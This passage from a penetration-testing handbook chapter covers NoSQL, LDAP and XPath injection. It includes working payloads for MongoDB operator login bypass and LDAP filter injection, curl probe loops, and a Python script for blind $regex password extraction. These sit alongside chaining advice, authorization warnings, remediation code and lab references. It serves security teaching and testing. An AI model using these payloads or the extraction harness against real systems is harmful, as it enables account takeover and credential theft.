- Element values may be split across CDATA or sibling nodes; `string(//user/password)` returns the first text node's string value; use `//user[username='admin']/password/text()` when needed.
- `translate()` implements a poor-man's case-insensitive equality: `translate(password,'ABC','abc')='abc'`.
- XPath 1.0 numeric conversion of non-numeric strings yields `NaN`, so ordering (`>` / `<`) on string values is unreliable; stick to equality/substring tests unless running XPath 2.0.
- XML namespaces: XPath 1.0 predicates over default namespaces need registered prefixes; if the application supplies them, brute-forcing namespace prefixes is rarely worth it — pivot to another input.

---

## 8. Chains

| Primitive | Chain | Result / notes |
|---|---|---|
| MongoDB auth bypass | → admin session → admin API / report export | Admin takeover; confirm with `/api/me`; see [13-access-control-idor.md](13-access-control-idor.md) |
| MongoDB read via injection | → password hashes / API keys / reset tokens | Credential exposure; hash cracking only with authorization |
| LDAP auth bypass | → directory search → group/ACL reconnaissance | Path to AD privilege escalation; see [chains/08-auth-bypass-to-admin.md](../chains/08-auth-bypass-to-admin.md) |
| LDAP attribute read | → service account hints / LAPS password / `memberOf` | Lateral movement chain; verify ACLs before claiming secrets |
| LDAP filter injection in password reset | → reset another user's credential / account enumeration | Account takeover if token binding is weak; see [14-auth-session-jwt-oauth-saml.md](14-auth-session-jwt-oauth-saml.md) |
| XPath injection | → XML credential store read → login as admin | Application takeover; XPath 2.0 `unparsed-text()` may read local files |
| XPath 2.0 `doc()` | → SSRF to internal services / metadata | Only in permissive processors; chain like [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md) |
| Redis command injection / exposure | → config rewrite / key theft / cron or key write (lab only) | Requires reachable Redis and no auth; never run destructive commands; [06-ssrf.md](06-ssrf.md) |
| Second-order NoSQL injection | → stored filter evaluated by admin job | Privileged context with weaker input filtering; see [chains/00-chain-engineering.md](../chains/00-chain-engineering.md) |

**CSRF link:** NoSQL auth bypass + stored session cookie may combine with CSRF on an admin panel; see [04-csrf.md](04-csrf.md). **XSS link:** any injection that gives login as admin can be chained to stored XSS panels; see [03-xss.md](03-xss.md).

### 8.1 Worked chain — MongoDB operator injection → admin → data exposure

1. Login as `admin` with `{"password":{"$ne":"x"}}` returns a session; `/api/me` confirms `role: admin`.
2. Enumerate only endpoints reachable by admin; pick one read-only endpoint that proves impact (for example `/api/admin/users?limit=1`).
3. Record one redacted record, not the entire table.
4. Report root cause (untyped `req.body.password` passed as MongoDB filter), paired payloads, and remediation. Stop before modifying users or permissions.

### 8.2 Worked chain — LDAP search injection → reset token to ATO

1. Password-reset lookup uses `(&(mail=$email)(objectClass=person))`; injecting `victim@example.test)(|(mail=*` broadens the match.
2. If the reset flow returns or sends a token tied to the first matched record, determine which account is selected. If it is your own test account, stop; selecting another real user is T3 and requires explicit authorization.
3. A safer proof: enumerate whether an email exists via `x@example.test` vs `*)(mail=zzzz*`; report user enumeration as a lower tier if token issuance cannot be safely tested.

---

## 9. Real-world patterns

1. **Mongoose/Express JSON bodies are the biggest source.** APIs that accept `application/json` and forward `req.body` into `findOne` are vulnerable even when the UI only sends strings. Mobile clients and partner APIs often send different shapes to the same endpoint.
2. **Password hashing in application code changes the exploit.** A bcrypt/argon2 verification step after user lookup usually defeats object injection on the password field. Look for code paths that compare password directly in the DB, or inject the **username** object to select a different user, then observe whether the second factor fails.
3. **Auth bypass is not always admin.** An operator payload that matches the first document may log you into a random low-privilege user. Always identify the landed account; the impact may be "login as arbitrary user" rather than admin.
4. **Wildcard LDAP filters are presence tests.** `(userPassword=*)` does not verify a password; it only checks the attribute exists. Knowing whether an app treats "search returned an entry" as proof of authentication is the key triage question.
5. **AD apps rarely compare `userPassword`.** Most bind against AD. Filter injection may produce enumeration or select a DN, but the bind is still a real password check. Confirm what the server does after the search.
6. **XPath injection survives in XML config/SOAP layers.** Modern REST apps rarely build raw XPath, but legacy Java, .NET, and SOAP/RBAC engines still do. Test every input that reaches XML lookups, including WS-Security usernames and SAML attribute consumers.
7. **Operator injection has many transports.** JSON keys, form arrays, query strings, GraphQL JSON scalars, and second-order stored JSON all reach the same driver. A filter on one transport does not protect another.
8. **Blind extraction is noisy and slow.** Prove the oracle, extract only a short marker, and report the mechanism and impact; do not enumerate every directory user or document.

---

## 10. Tooling and automation

### 10.1 Manual-first workflow

1. Capture the raw request in Burp Repeater or as a `curl` command.
2. Record baseline, negative control, and positive probe with status, length, timing, and session effect.
3. Use Burp Intruder or a small Python script only after the oracle is stable.
4. Save raw requests/responses under your engagement workspace per [docs/00-reading-guide.md](../docs/00-reading-guide.md).

### 10.2 `curl` probes

```bash
# Baseline vs operator (JSON)
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' -X POST "https://$TARGET/api/auth/login" \
  -H 'Content-Type: application/json' -d '{"username":"test-user","password":"wrong"}'
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' -X POST "https://$TARGET/api/auth/login" \
  -H 'Content-Type: application/json' -d '{"username":"test-user","password":{"$ne":"x"}}'

# Confirm identity after login
curl -sk -b cookies.txt "https://$TARGET/api/me"

# Operator matrix via form encoding
for p in '$ne=x' '$gt=' '$regex=^.*$' '$exists=true'; do
  code=$(curl -sk -o /dev/null -w '%{http_code}' -X POST "https://$TARGET/api/auth/login" \
    -d "username=test-user&password[$p]")
  printf '%-14s %s\n' "$p" "$code"
done
```

### 10.3 Custom Python harness (blind extraction with paired controls)

```python
import json, re, sys, time, requests

BASE = "https://$TARGET"
S = requests.Session()

def oracle(field: str, regex: str) -> bool:
    """True if the application accepts the condition. Always send a false control too."""
    payload = {"username": "admin", "password": {"$regex": regex}}
    r = S.post(f"{BASE}/api/auth/login", json=payload, timeout=10)
    return r.status_code == 200 and "invalid" not in r.text.lower()

# Prove the oracle with a known-true and known-false condition before extracting.
assert oracle("password", "^.*$") is True
assert oracle("password", "^$") is False

prefix = ""
charset = "abcdefghijklmnopqrstuvwxyz0123456789$./"
for _ in range(8):                      # cap: extract a short prefix, not the whole secret
    for c in charset:
        if oracle("password", "^" + re.escape(prefix + c)):
            prefix += c
            print("prefix:", prefix)
            break
    else:
        break
    time.sleep(0.2)                     # rate-limit
print("Confirmed prefix:", prefix)
```

Adapt field names and success detection to the target. Never run this against production accounts without explicit authorization for data access; cap extraction length and stop at proof.

### 10.4 Tools

- **Burp Suite** — Repeater/Intruder for JSON operator mutation, paired controls, and macro/session handling; manual header/body edits are often faster than scanners for NoSQL.
- **NoSQLMap** — legacy scanner for MongoDB/NoSQL injection; useful for lab discovery, but noisy and outdated. Verify every hit manually.
- **NoSQL injection wordlists / SecLists** — operator payload lists for fuzzing JSON and form parameters.
- **ffuf** — parameter discovery (`-w $WORDLIST`) for hidden `filter`, `where`, `sort`, `include` inputs before targeted injection.
- **LDAP tools** — `ldapsearch` (OpenLDAP clients), `ldapdomaindump`/`BloodHound` (AD enumeration, only with authorization) for verifying directory query behavior in a lab; `JXplorer`/Apache Directory Studio for browsing.
- **XPath** — browser XPath evaluator or `xmllint --xpath`/`lxml` in a local lab to validate predicate syntax before sending it to a target.
- **FFUF/Intruder with a paired oracle** — avoid raw boolean payload lists that do not compare a negative control.

---

## 11. Remediation

### 11.1 Root-cause fixes

**MongoDB / document stores**

1. **Type-check and coerce inputs before the query.** For fields that must be strings, reject non-strings early:

```js
function asString(v, max = 256) {
  if (typeof v !== "string" || v.length === 0 || v.length > max) throw new Error("invalid");
  return v;
}
const username = asString(req.body.username);
const password = asString(req.body.password);
const user = await db.collection("users").findOne({ username, password });
```

Better: fetch the user by the typed `username`, then verify the password in application code with bcrypt/argon2/scrypt; never pass a password filter to the database.

2. **Allowlist filter keys and operators.** Build filters programmatically from named fields; never spread request bodies or accept arbitrary `filter` objects. Do not let users supply `$where`, `$expr`, `$function`, `$lookup`, `$merge`, `$out`, or raw pipeline stages.
3. **Disable server-side JavaScript** when not required: run `mongod` with `--noscripting` or set `security.javascriptEnabled: false` in `mongod.conf` (MongoDB 4.4+). Reject `$where` and `$function` in a query allowlist for defense in depth.
4. **Use schema validation** (MongoDB JSON Schema validator on collections) to constrain field types, and ODM strict schemas. Schema validation is defense in depth, not a substitute for typed filters.
5. **Do not expose CouchDB/Elasticsearch APIs directly.** Put an application layer in front that constructs selectors/queries from allowlisted fields; restrict Elasticsearch scripts and `query_string`; require authentication and least-privilege roles on CouchDB.
6. **Escape or parameterize in other stores.** Redis: use parameterized client calls/arrays, never concatenate user input into commands; disable/rename dangerous commands for app users; require auth and network isolation.

**LDAP**

1. **Escape every assertion value with RFC 4515 escaping** (`\`, `*`, `(`, `)`, NUL → `\5c`, `\2a`, `\28`, `\29`, `\00`) before inserting into a filter, using a well-tested library encoder (for example Spring LDAP's `LdapEncoder.filterEncode`).
2. **Escape DNs separately with RFC 4514 rules** when input becomes part of a DN; validate DNs against expected structure and base DN.
3. **Allowlist attribute names and filter templates.** Never let users choose arbitrary attributes or boolean operators. Prefer server-side query builders that take attribute/value pairs and construct balanced filters.
4. **Use bind-based authentication correctly:** search with an escaped filter using a least-privileged service account, then bind as the returned DN with the user's supplied password and verify the bind result. Do not treat a search hit as authentication. Never fall back to anonymous bind on failure.
5. **Least privilege on the directory:** restrict the service bind account's read access to required attributes; block reads of `userPassword`, `unicodePwd`, LAPS attributes, and sensitive group objects unless explicitly needed. Use LDAPS and modern TLS.
6. **Avoid NUL/control characters** in inputs; reject them at the boundary. Modern SDKs usually handle this, but legacy C libraries may not.

**XPath**

1. **Avoid dynamic XPath strings.** Use precompiled XPath expressions with variables (`XPathExpression`/`XPathVariableResolver` in Java, `lxml` variables, .NET `XPathExpression.SetContext` with custom `XsltContext`) so values cannot become syntax.
2. **If dynamic construction is unavoidable, validate values strictly** (length, character set, expected type) and reject quotes, parentheses, and operators; escape safely for the exact quote context. Do not rely on denylists for punctuation.
3. **Prefer a typed/structured XML lookup** (object binding, map keys, schema-validated fields) over evaluating XPath built from user data. Allowlist any user-selectable field names.
4. **Restrict XPath 2.0 processors:** disable `doc()`, `collection()`, `unparsed-text()`, and external/extension functions, and configure allowed protocols/URIs. Deny network access from the XML processor unless required.
5. **Least privilege for XML processing:** run in a low-privilege process, disable external DTD/entity resolution as covered in [07-xxe.md](07-xxe.md), and do not expose XPath error text to users.

### 11.2 Defense in depth

- **Least-privilege data-store accounts:** app DB user gets only required collection/table operations and fields; no admin roles, no file/network primitives, no cross-database access.
- **WAF/RASP** as speed bumps and alerting, not primary controls. Normalize JSON, form bodies, and query strings consistently; log blocked operator payloads (`$ne`, `$where`, `|(`, `uid=*`, XPath boolean strings).
- **Error handling:** generic client errors; log driver/parser details server-side only. Stack traces are a gift to testers fingerprinting the backend.
- **Monitoring/alerting:** login anomalies, unusual operator objects in query logs, bursts of LDAP search filters with wildcards, XPath evaluation errors, high query latency from `$where`/regex.
- **SAST/code review:** grep for `findOne(req.body`, `find({...req.body`, `$where`, `$expr`, `$function`, concatenated LDAP filters, `ldap_search`, `XPath`, `xpath(`, `selectNodes`, `evaluate(`.
- **Tests:** unit tests that pass `{"$ne":"x"}`, arrays, duplicate keys, unicode-escaped `$` keys, LDAP metacharacters, and XPath quotes; assert rejection at the boundary. Regression tests for every fixed finding.
- **Secrets hygiene:** directory service credentials, bind passwords, and LAPS values should be rotated if exposed; never store secrets in `description`, `comment`, or readable LAPS attributes without ACLs.

---

## 12. Checklist

- [ ] Mapped all JSON, form, query, GraphQL, and XML inputs that reach Mongo/LDAP/XPath sinks
- [ ] Baseline recorded for each candidate input
- [ ] Negative control of the same shape sent for every positive probe
- [ ] MongoDB operator tests: `$ne`, `$gt`, `$regex`, `$exists`, `$in`, `$expr`, `$where` (only if full filter control)
- [ ] Tested JSON body, form `password[$ne]=x`, query-string nesting, duplicate keys, unicode-escaped keys
- [ ] Confirmed session identity after any auth bypass; did not assume admin
- [ ] LDAP: filter metacharacters, wildcard presence, balanced OR injection, DN context, null byte/encoding behavior tested
- [ ] LDAP: distinguished search-then-bind vs attribute-compare auth; confirmed actual bind result
- [ ] LDAP: checked only necessary AD attributes; did not exfiltrate directory data beyond proof
- [ ] XPath: single-field and two-field bypasses; true/false controls; attribute vs element context; XPath 1.0 vs 2.0
- [ ] Checked for second-order storage and evaluation
- [ ] Checked related stores (CouchDB, Elasticsearch, Redis) only within in-scope surface
- [ ] Escalated no further than needed; timing/regex probes kept minimal; no DoS
- [ ] Raw requests/responses and exact payloads captured; timestamps and repeat counts recorded
- [ ] Remediation names root cause (typed input/parameterization) plus defense in depth
- [ ] Test data/accounts cleaned up; no persistence left behind

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — NoSQL injection labs (operator injection in JSON and form-encoded login; blind NoSQL injection via `$regex` and `$where`), LDAP injection labs, and XPath injection labs (authentication bypass, blind extraction).
- **OWASP Juice Shop** — NoSQL injection challenges (login bypass, review manipulation) and related auth logic labs.
- **DVWA**, **bWAPP**, **OWASP WebGoat** — legacy injection and LDAP-style login labs; use only in isolated networks.
- **HackTheBox** web challenges and **TryHackMe** rooms covering NoSQL/LDAP/XPath auth bypass; **PentesterLab** exercises on LDAP and NoSQL.
- **OWASP**: Injection Prevention Cheat Sheet; LDAP Injection Prevention Cheat Sheet; XPath Injection Prevention Cheat Sheet; Query Parameterization Cheat Sheet; WSTG-INPV-05/06/07 (SQL/NoSQL or related injection tests), WSTG-IDNT.
- **RFC 4515** — LDAP: String Representation of Search Filters; **RFC 4514** — LDAP Distinguished Names; **RFC 2254** (historic predecessor).
- **MongoDB documentation** — query operators, `$where`/server-side JavaScript restrictions, `$expr`, `$function`, `security.javascriptEnabled`/`--noscripting`, aggregation pipeline stages.
- **NoSQLMap** and **SecLists** — lab discovery and payload references; verify manually.
- **OWASP CRS / ModSecurity** — use in a local lab to study operator/WAF parsing differentials.

**Next:** [03 XSS](03-xss.md) · [01 SQL injection](01-sql-injection.md) · [Injection primer](../docs/02-injection-primer.md) · [Chains: auth bypass to admin](../chains/08-auth-bypass-to-admin.md) · [Checklist: API](../checklists/api.md)
